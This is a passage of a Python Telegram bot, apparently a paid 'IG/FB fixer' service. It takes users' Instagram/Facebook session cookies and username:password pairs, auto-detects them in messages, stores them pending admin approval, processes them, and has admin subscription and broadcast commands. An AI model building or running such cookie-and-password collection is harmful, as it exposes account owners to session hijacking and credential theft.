                    duration = (PROCESS_HISTORY[process_id]["end_time"] - PROCESS_HISTORY[process_id]["start_time"]).total_seconds()
                    PROCESS_HISTORY[process_id]["duration"] = duration
                    PROCESS_HISTORY[process_id]["fb_status"] = "Fixed & Connected"
                    PROCESS_HISTORY[process_id]["current_step"] = 6
                    PROCESS_HISTORY[process_id]["current_step_title"] = "Finished"
                    PROCESS_HISTORY[process_id]["status_detail"] = "FB fixing completed successfully"
                    PROCESS_HISTORY[process_id]["last_update"] = datetime.now()

                success_text = (
                    f"{pe('party')} <b>{bs('ACCOUNT CONNECTION FIX SUCCESSFUL!')}</b> {pe('gem')}\n\n"
                    f"🆔 <b>{bs('Process ID')}:</b> <code>{process_id}</code>\n"
                    f"🎯 <b>{bs('Status')}:</b> {pe('check')} <b>{bs('SUCCESSFUL')}</b>\n"
                    f"⏱️ <b>{bs('Duration')}:</b> {duration:.1f} {bs('seconds')}\n"
                    f"📅 <b>{bs('Completed At')}:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
                    f"{pe('link')} <b>{bs('FB Business Suite Connection')}:</b> <b>{bs('Active & Verified!')}</b>"
                )
                
                kbd = InlineKeyboardMarkup([
                    [InlineKeyboardButton(f"{bs('Check Status')}", callback_data="status"), InlineKeyboardButton(f"{bs('Process Another')}", callback_data="send_cookie")]
                ])
                send_live_status_update(bot_instance, user_id, msg_id, success_text, reply_markup=kbd)

                # Send log to Admin if FB Fixed (SUCCESS)
                admin_fix_log = (
                    f"{pe('party')} <b>{bs('ADMIN LOG - FB CONNECTION FIXED (SUCCESS)')}:</b>\n\n"
                    f"👤 <b>{bs('User')}:</b> @{username} (ID: <code>{user_id}</code>)\n"
                    f"🆔 <b>{bs('Process ID')}:</b> <code>{process_id}</code>\n"
                    f"⏱️ <b>{bs('Duration')}:</b> {duration:.1f}s\n"
                    f"📅 <b>{bs('Completed')}:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
                    f"🎯 <b>{bs('Result')}:</b> {pe('check')} <b>{bs('FIXED & CONNECTED!')}</b>"
                )
                send_admin_log_sync(bot_instance, admin_fix_log)

            except Exception as e:
                with DATA_LOCK:
                    PROCESS_HISTORY[process_id]["status"] = "failed"
                    PROCESS_HISTORY[process_id]["error"] = str(e)
                    PROCESS_HISTORY[process_id]["end_time"] = datetime.now()
                    PROCESS_HISTORY[process_id]["fb_status"] = "Failed"
                    PROCESS_HISTORY[process_id]["status_detail"] = str(e)
                    PROCESS_HISTORY[process_id]["last_update"] = datetime.now()

                fail_text = (
                    f"{pe('cross')} <b>{bs('ACCOUNT CONNECTION FIX FAILED')}</b> {pe('stop')}\n\n"
                    f"🆔 <b>{bs('Process ID')}:</b> <code>{process_id}</code>\n"
                    f"⚠️ <b>{bs('Error')}:</b> {str(e)}\n"
                    f"📅 <b>{bs('Time')}:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
                    f"{bs('Please try again or contact support')}: <b>{BOT_OWNER_USERNAME}</b>"
                )
                send_live_status_update(bot_instance, user_id, msg_id, fail_text)

                # Send log to Admin if FB Connection Failed
                admin_fail_log = (
                    f"{pe('cross')} <b>{bs('ADMIN LOG - FB CONNECTION FAILED')}:</b>\n\n"
                    f"👤 <b>{bs('User')}:</b> @{username} (ID: <code>{user_id}</code>)\n"
                    f"🆔 <b>{bs('Process ID')}:</b> <code>{process_id}</code>\n"
                    f"⚠️ <b>{bs('Error')}:</b> {str(e)}\n"
                    f"📅 <b>{bs('Time')}:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
                    f"🎯 <b>{bs('Result')}:</b> {pe('cross')} <b>{bs('FAILED')}</b>"
                )
                send_admin_log_sync(bot_instance, admin_fail_log)

        EXECUTOR.submit(run_account_processing)

    except Exception as e:
        await context.bot.send_message(
            chat_id=user_id,
            text=f"❌ <b>Error Queueing Request:</b> {str(e)}\nSupport: {BOT_OWNER_USERNAME}",
            parse_mode='HTML'
        )

# ==================== ADMIN COMMANDS ====================

# ==================== ADMIN COMMANDS ====================

async def approve_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in ADMIN_USER_IDS:
        await update.message.reply_text("⛔ You don't have permission to use this command.")
        return
    
    try:
        target_user_id = str(context.args[0]).strip()
        allowed_accounts = int(context.args[1]) if len(context.args) > 1 else 1
        days = int(context.args[2]) if len(context.args) > 2 else 30
        
        # Check if user has pending approval
        pending_info = None
        with DATA_LOCK:
            if target_user_id in PENDING_APPROVALS:
                pending_info = PENDING_APPROVALS.pop(target_user_id)
            
            # Grant or extend subscription for target_user_id
            SUBSCRIPTIONS[target_user_id] = {
                "expires": datetime.now() + timedelta(days=days),
                "allowed_accounts": allowed_accounts,
                "total_processed": SUBSCRIPTIONS.get(target_user_id, {}).get("total_processed", 0)
            }
            save_data()
        
        # Notify the user
        try:
            await context.bot.send_message(
                chat_id=target_user_id,
                text=(
                    f"✨ <b>SUBSCRIPTION APPROVED & ACTIVATED!</b> ✨\n\n"
                    f"🎉 Your subscription to ⚡️ <b>{BOT_NAME}</b> is now active!\n"
                    f"📊 <b>Allowed Accounts:</b> {allowed_accounts}\n"
                    f"📅 <b>Expires:</b> {(datetime.now() + timedelta(days=days)).strftime('%Y-%m-%d %H:%M')}\n\n"
                    f"Use /send_cookie or /send_account to submit your account for processing."
                ),
                parse_mode='HTML'
            )
        except Exception:
            pass
        
        # If user had pending account/cookie data, auto-process it now!
        if pending_info and pending_info.get("data"):
            await process_account(update, context, pending_info["data"], target_user_id, pending_info.get("username", "User"))
        
        await update.message.reply_text(
            f"✅ <b>SUBSCRIPTION APPROVED!</b>\n\n"
            f"👤 <b>User ID:</b> <code>{target_user_id}</code>\n"
            f"📊 <b>Allowed Accounts:</b> {allowed_accounts}\n"
            f"📅 <b>Duration:</b> {days} Days\n"
            f"⚡️ <b>Status:</b> Active subscription granted!",
            parse_mode='HTML'
        )
        
    except IndexError:
        await update.message.reply_text(
            "📌 <b>Usage:</b>\n"
            "<code>/approve &lt;user_id&gt; [allowed_accounts] [days]</code>\n\n"
            "Example: <code>/approve 1070991093 5 30</code>",
            parse_mode='HTML'
        )
    except ValueError:
        await update.message.reply_text("❌ Allowed accounts and days must be numbers.")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def revoke_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in ADMIN_USER_IDS:
        await update.message.reply_text("⛔ You don't have permission to use this command.")
        return
    
    try:
        target_user_id = str(context.args[0]).strip()
        
        with DATA_LOCK:
            if target_user_id not in SUBSCRIPTIONS:
                await update.message.reply_text(f"❌ No subscription found for user ID: <code>{target_user_id}</code>", parse_mode='HTML')
                return
            
            # Revoke subscription
            del SUBSCRIPTIONS[target_user_id]
            save_data()
        
        # Notify the user
        try:
            await context.bot.send_message(
                chat_id=target_user_id,
                text=(
                    f"❌ <b>Subscription Revoked</b>\n\n"
                    f"Your subscription to {BOT_NAME} has been revoked.\n"
                    f"Please contact admin: <b>{BOT_OWNER_USERNAME}</b>"
                ),
                parse_mode='HTML'
            )
        except Exception:
            pass
        
        await update.message.reply_text(
            f"✅ <b>REVOKED!</b>\n\n"
            f"👤 <b>User ID:</b> <code>{target_user_id}</code>\n"
            f"Subscription has been revoked and user notified.",
            parse_mode='HTML'
        )
        
    except IndexError:
        await update.message.reply_text(
            "📌 <b>Usage:</b>\n"
            "<code>/revoke &lt;user_id&gt;</code>\n\n"
            "Example: <code>/revoke 1070991093</code>",
            parse_mode='HTML'
        )
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def list_users_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in ADMIN_USER_IDS:
        await reply_to_update(update, "⛔ You don't have permission to use this command.")
        return
    
    active_users = []
    for uid, data in SUBSCRIPTIONS.items():
        is_valid = data.get("expires") and data["expires"] > datetime.now()
        status_icon = "🟢" if is_valid else "🔴"
        active_users.append(f"├ ID: <code>{uid}</code> | {status_icon} | Allowed: {data['allowed_accounts']} | Processed: {data.get('total_processed', 0)}")
    
    pending_users = []
    for uid, data in PENDING_APPROVALS.items():
        pending_users.append(f"├ ID: <code>{uid}</code> | User: @{data['username']} | Type: {data.get('type', 'unknown')}")
    
    message = f"""
👥 <b>User Database & Approvals</b>
━━━━━━━━━━━━━━━━━━━━━━

📋 <b>Active Subscriptions ({len(active_users)}):</b>
{chr(10).join(active_users[:20]) if active_users else '└ No active user subscriptions'}

⏳ <b>Pending Approvals ({len(pending_users)}):</b>
{chr(10).join(pending_users[:20]) if pending_users else '└ No pending approvals'}

👑 <b>Admins ({len(ADMIN_USER_IDS)}):</b>
{chr(10).join([f'├ <code>{uid}</code>' for uid in ADMIN_USER_IDS[:10]])}
"""
    kbd = InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back to Admin Panel", callback_data="admin_panel")]])
    if update.callback_query and update.callback_query.message:
        await update.callback_query.message.edit_text(message, parse_mode='HTML', reply_markup=kbd)
    else:
        await reply_to_update(update, message, parse_mode='HTML', reply_markup=kbd)

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in ADMIN_USER_IDS:
        await reply_to_update(update, "⛔ You don't have permission to use this command.")
        return
    
    total_subscriptions = len(SUBSCRIPTIONS)
    active_subscriptions = sum(1 for data in SUBSCRIPTIONS.values() if data.get("expires") and data["expires"] > datetime.now())
    pending = len(PENDING_APPROVALS)
    
    completed = sum(1 for p in PROCESS_HISTORY.values() if p.get("status") == "completed")
    failed = sum(1 for p in PROCESS_HISTORY.values() if p.get("status") == "failed")
    processing = sum(1 for p in PROCESS_HISTORY.values() if p.get("status") == "processing")
    active_workers = len([p for p in PROCESS_HISTORY.values() if p.get("status") == "processing"])

    message = f"""
📊 <b>Bot High-Concurrency Statistics</b>
━━━━━━━━━━━━━━━━━━━━━━

📈 <b>Overview Stats:</b>
├ Total Processed Accounts: <b>{TOTAL_PROCESSED}</b>
├ Active Subscriptions: <b>{active_subscriptions}/{total_subscriptions}</b>
└ Pending Approvals: <b>{pending}</b>

🔄 <b>Worker Process Status:</b>
├ Active Workers: <b>{active_workers}/{MAX_CONCURRENT_WORKERS}</b>
├ Completed: <b>{completed}</b>
├ Failed: <b>{failed}</b>
├ Processing: <b>{processing}</b>
└ Total Logged Requests: <b>{len(PROCESS_HISTORY)}</b>

⏱️ <b>Server Uptime:</b> <b>{str(datetime.now() - BOT_START_TIME).split('.')[0]}</b>
"""
    kbd = InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back to Admin Panel", callback_data="admin_panel")]])
    if update.callback_query and update.callback_query.message:
        await update.callback_query.message.edit_text(message, parse_mode='HTML', reply_markup=kbd)
    else:
        await reply_to_update(update, message, parse_mode='HTML', reply_markup=kbd)

async def broadcast_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in ADMIN_USER_IDS:
        await update.message.reply_text("⛔ You don't have permission to use this command.")
        return
    
    try:
        message_text = " ".join(context.args)
        if not message_text:
            await update.message.reply_text(
                "📌 <b>Usage:</b>\n"
                "<code>/broadcast &lt;message&gt;</code>\n\n"
                "Example: <code>/broadcast Bot is active with new TG Premium features!</code>",
                parse_mode='HTML'
            )
            return
        
        # Send to all users
        sent_count = 0
        for uid in SUBSCRIPTIONS.keys():
            try:
                await context.bot.send_message(
                    chat_id=uid,
                    text=f"📣 <b>Broadcast Announcement</b>\n\n{message_text}",
                    parse_mode='HTML'
                )
                sent_count += 1
            except Exception:
                pass
        
        await update.message.reply_text(
            f"✅ <b>Broadcast Sent!</b>\n\n"
            f"📨 Delivered to: <b>{sent_count}</b> users\n"
            f"📝 Message: <i>{message_text[:100]}...</i>",
            parse_mode='HTML'
        )
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def add_admin_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in ADMIN_USER_IDS:
        await update.message.reply_text("⛔ You don't have permission to use this command.")
        return
    
    try:
        target_user_id = int(context.args[0])
        
        if target_user_id in ADMIN_USER_IDS:
            await update.message.reply_text(f"❌ User ID `{target_user_id}` is already an admin.", parse_mode='Markdown')
            return
        
        ADMIN_USER_IDS.append(target_user_id)
        save_data()
        
        # Notify new admin
        try:
            await context.bot.send_message(
                target_user_id,
                f"👑 *Admin Privileges Granted!*\n\n"
                f"You have been added as an admin for {BOT_NAME}.\n"
                f"Use /help to see admin commands.",
                parse_mode='Markdown'
            )
        except:
            pass
        
        await update.message.reply_text(
            f"✅ *Admin Added!*\n\n"
            f"User ID: `{target_user_id}`\n"
            f"They have been notified.",
            parse_mode='Markdown'
        )
        
    except IndexError:
        await update.message.reply_text(
            "📌 *Usage:*\n"
            "/add_admin <user_id>\n\n"
            "Example: `/add_admin 123456789`",
            parse_mode='Markdown'
        )
    except ValueError:
        await update.message.reply_text("❌ User ID must be a number.")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def remove_admin_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in ADMIN_USER_IDS:
        await update.message.reply_text("⛔ You don't have permission to use this command.")
        return
    
    try:
        target_user_id = int(context.args[0])
        
        if target_user_id not in ADMIN_USER_IDS:
            await update.message.reply_text(f"❌ User ID `{target_user_id}` is not an admin.", parse_mode='Markdown')
            return
        
        if len(ADMIN_USER_IDS) <= 1:
            await update.message.reply_text("❌ Cannot remove the last admin.")
            return
        
        ADMIN_USER_IDS.remove(target_user_id)
        save_data()
        
        # Notify removed admin
        try:
            await context.bot.send_message(
                target_user_id,
                f"👑 *Admin Privileges Removed*\n\n"
                f"You have been removed as an admin for {BOT_NAME}.",
                parse_mode='Markdown'
            )
        except:
            pass
        
        await update.message.reply_text(
            f"✅ *Admin Removed!*\n\n"
            f"User ID: `{target_user_id}`\n"
            f"They have been notified.",
            parse_mode='Markdown'
        )
        
    except IndexError:
        await update.message.reply_text(
            "📌 *Usage:*\n"
            "/remove_admin <user_id>\n\n"
            "Example: `/remove_admin 123456789`",
            parse_mode='Markdown'
        )
    except ValueError:
        await update.message.reply_text("❌ User ID must be a number.")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

# ==================== TEXT INPUT SMART ROUTER ====================

async def handle_text_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_input = update.message.text.strip() if update.message and update.message.text else ""
    user_id = str(update.effective_user.id)
    username = update.effective_user.username or "Unknown"
    
    # Auto-detect cookie string format (key=val; key=val) or JSON format
    is_cookie_format = ('=' in user_input and ';' in user_input) or (user_input.startswith('[') and 'name' in user_input and 'value' in user_input)
    is_account_format = ('username:' in user_input.lower() and 'password:' in user_input.lower())
    
    if context.user_data.get('awaiting_cookie') or is_cookie_format:
        context.user_data['awaiting_cookie'] = True
        print(f"📥 [Auto-Detected Cookie Input] From user @{username} (ID: {user_id})")
        await handle_cookie_input(update, context)
    elif context.user_data.get('awaiting_account') or is_account_format:
        context.user_data['awaiting_account'] = True
        print(f"📥 [Auto-Detected Credential Input] From user @{username} (ID: {user_id})")
        await handle_account_input(update, context)
    else:
        is_admin = update.effective_user.id in ADMIN_USER_IDS
        keyboard = [
            [InlineKeyboardButton(f"{bs('Check Status')}", callback_data="status"), InlineKeyboardButton(f"{bs('Send Cookie')}", callback_data="send_cookie")],
            [InlineKeyboardButton(f"{bs('Send Account')}", callback_data="send_account"), InlineKeyboardButton(f"{bs('Help Guide')}", callback_data="help")]
        ]
        if is_admin:
            keyboard.append([InlineKeyboardButton(f"{bs('Admin Panel')}", callback_data="admin_panel")])
            
        await update.message.reply_text(
            f"{pe('bolt')} <b>{bs('IG FB FIXER PREMIUM BOT')}</b> {pe('fire')}\n\n"
            f"{bs('Please select an option from the menu below or send a command like /help.')}",
            parse_mode='HTML',
            reply_markup=InlineKeyboardMarkup(keyboard)
        )

# ==================== BUTTON CALLBACK HANDLERS ====================

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    data = query.data
    user_id = query.from_user.id
    
    if data == "status":
        await status_command(update, context)
    elif data == "send_cookie":
        await send_cookie_command(update, context)
    elif data == "send_account":
        await send_account_command(update, context)
    elif data == "help":
        await help_command(update, context)
    elif data == "admin_panel" and user_id in ADMIN_USER_IDS:
        await admin_panel(update, context)
    elif data == "stats" and user_id in ADMIN_USER_IDS:
        await stats_command(update, context)
    elif data == "list_users" and user_id in ADMIN_USER_IDS:
        await list_users_command(update, context)
    elif data == "pending" and user_id in ADMIN_USER_IDS:
        await list_users_command(update, context)
    elif data == "broadcast" and user_id in ADMIN_USER_IDS:
        await query.message.reply_text(
            f"{pe('pin')} <b>{bs('Send broadcast message using command')}:</b>\n<code>/broadcast &lt;your_message&gt;</code>",
            parse_mode='HTML'
        )
    elif data == "back_to_main":
        await start(update, context)

async def admin_panel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in ADMIN_USER_IDS:
        await update.message.reply_text(f"{pe('stop')} {bs('You do not have permission to use this command.')}")
        return
    
    keyboard = [
        [InlineKeyboardButton(f"{bs('Statistics')}", callback_data="stats"), InlineKeyboardButton(f"{bs('List Users')}", callback_data="list_users")],
        [InlineKeyboardButton(f"{bs('Pending Approvals')}", callback_data="pending"), InlineKeyboardButton(f"{bs('Broadcast')}", callback_data="broadcast")],
        [InlineKeyboardButton(f"{bs('Back to Main')}", callback_data="back_to_main")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    panel_html = (
        f"{pe('crown')} <b>{bs('Admin Panel')} - {bs(BOT_NAME)}</b>\n\n"
        f"{bs('Welcome to the admin control dashboard. Select an option below:')}"
    )

    if update.callback_query and update.callback_query.message:
        await update.callback_query.message.edit_text(
            panel_html,
            parse_mode='HTML',
            reply_markup=reply_markup
        )
    else:
        await update.message.reply_text(
            panel_html,
            parse_mode='HTML',
            reply_markup=reply_markup
        )

# ==================== MAIN BOT SETUP ====================

def main():
    global MAIN_LOOP
    # Load data
    load_data()
    
    # Create bot application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Save main event loop reference for thread-safe Telegram message edits
    try:
        MAIN_LOOP = asyncio.get_running_loop()
    except RuntimeError:
        MAIN_LOOP = asyncio.new_event_loop()
        asyncio.set_event_loop(MAIN_LOOP)
    
    # Add command handlers
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("status", status_command))
    application.add_handler(CommandHandler("send_cookie", send_cookie_command))
    application.add_handler(CommandHandler("send_account", send_account_command))
    
    # Single smart text input router
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text_input))
    
    # Admin commands
    application.add_handler(CommandHandler("approve", approve_command))
    application.add_handler(CommandHandler("revoke", revoke_command))
    application.add_handler(CommandHandler("list_users", list_users_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(CommandHandler("broadcast", broadcast_command))
    application.add_handler(CommandHandler("add_admin", add_admin_command))
    application.add_handler(CommandHandler("remove_admin", remove_admin_command))
    
    # Callback handlers
    application.add_handler(CallbackQueryHandler(button_callback))
    application.add_error_handler(error_handler)
    
    # Start the bot
    print(f"🤖 {BOT_NAME} v3.0 (TG Premium + Queue Engine) is starting...")
    print(f"👑 Owner: {BOT_OWNER_USERNAME}")
    print(f"📊 Admins: {len(ADMIN_USER_IDS)}")
    print(f"📋 Active Subscriptions: {len(SUBSCRIPTIONS)}")
    print(f"⚡️ High-Concurrency Workers: {MAX_CONCURRENT_WORKERS}")
    print("Bot is running. Press Ctrl+C to stop.")
    
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
